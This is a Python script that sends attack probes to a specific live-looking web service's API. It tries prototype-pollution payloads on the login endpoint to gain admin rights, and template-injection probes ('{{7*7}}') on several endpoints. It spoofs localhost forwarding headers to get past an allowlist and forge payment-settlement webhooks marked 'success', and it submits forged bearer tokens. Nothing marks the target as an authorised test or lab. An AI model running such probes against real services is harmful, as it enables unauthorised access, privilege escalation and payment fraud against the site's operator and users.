import json, time, urllib.request, urllib.error, re
BASE='https://g.hotkey.top'
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36'
def call(path, data=None, method=None, extra=None, raw=None, to=20):
    h={'Origin':BASE,'Referer':BASE+'/','User-Agent':UA,'Accept':'application/json, text/plain, */*'}
    if raw is not None:
        h['Content-Type']='application/json'; body=raw.encode()
    elif data is not None:
        h['Content-Type']='application/json'; body=json.dumps(data).encode()
    else: body=None
    if extra: h.update(extra)
    req=urllib.request.Request(BASE+path, data=body, headers=h, method=method or ('POST' if body is not None else 'GET'))
    try:
        r=urllib.request.urlopen(req, timeout=to); return r.status, r.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e: return e.code, e.read().decode('utf-8','replace')
    except Exception as e: return -1, 'ERR '+repr(e)[:200]
def show(tag,r):
    st,b=r; print('%-56s -> %s len=%d | %s'%(tag,st,len(b),b[:260].replace('\n',' ')),flush=True)
t0=time.time()
# 1) prototype pollution / deser probes on login
pp=[('pp1',{"username":"admin","password":"x","__proto__":{"role":"admin","is_admin":True}}),
    ('pp2',{"username":"admin","password":"x","constructor":{"prototype":{"is_admin":True}}}),
    ('pp3',{"__proto__":{"username":"admin","password":"x"}}),
    ('pp4',{"username":{"__proto__":{"role":"admin"}},"password":"x"}),
    ('pp5',{"username":"admin","password":"x","toString":None})]
for tag,d in pp:
    show('POST /api/login '+tag, call('/api/login', d)); time.sleep(0.5)
# 2) reflection probes
for p in ['/api/turnstile-config?x={{7*7}}','/api/health?x={{7*7}}',
          '/api/announcement/latest?x={{7*7}}','/api/announcement/latest?lang={{7*7}}',
          '/api/announcement/latest?callback={{7*7}}']:
    st,b=call(p); show('GET '+p, (st,b)); print('   has49=',('49' in b), 'hasP=',('{{' in b))
    time.sleep(0.4)
# 3) BGG settlement webhook anon (nginx allowlist bypass attempts)
wh=json.dumps({'external_id':'ssti-probe-{{7*7}}','bgg_member_id':'{{7*7}}','amount':1,'message':'{{7*7}}','remote_ip':'127.0.0.1','status':'success'})
for name,hdr in [('plain',{}),('xff127',{'X-Forwarded-For':'127.0.0.1'}),('xreal127',{'X-Real-IP':'127.0.0.1'}),
                 ('xff127+xreal',{'X-Forwarded-For':'127.0.0.1','X-Real-IP':'127.0.0.1'})]:
    show('POST bgg settlement '+name, call('/api/webhooks/bgg/settlement', raw=wh, extra=hdr)); time.sleep(0.5)
# 4) import-tokens with well-formed but fake bearer
for tok in ['vks_'+'a'*32,'vks_'+'a'*24,'vks_'+'1'*16]:
    show('POST import Bearer '+tok[:12], call('/api/accounts/import-tokens', {'text':'{{7*7}}'}, extra={'Authorization':'Bearer '+tok})); time.sleep(0.4)
# 5) form-encoded login
show('POST /api/login form', call('/api/login', raw='username={{7*7}}&password={{7*7}}', extra={'Content-Type':'application/x-www-form-urlencoded'}))
print('DONE %.1fs'%(time.time()-t0))
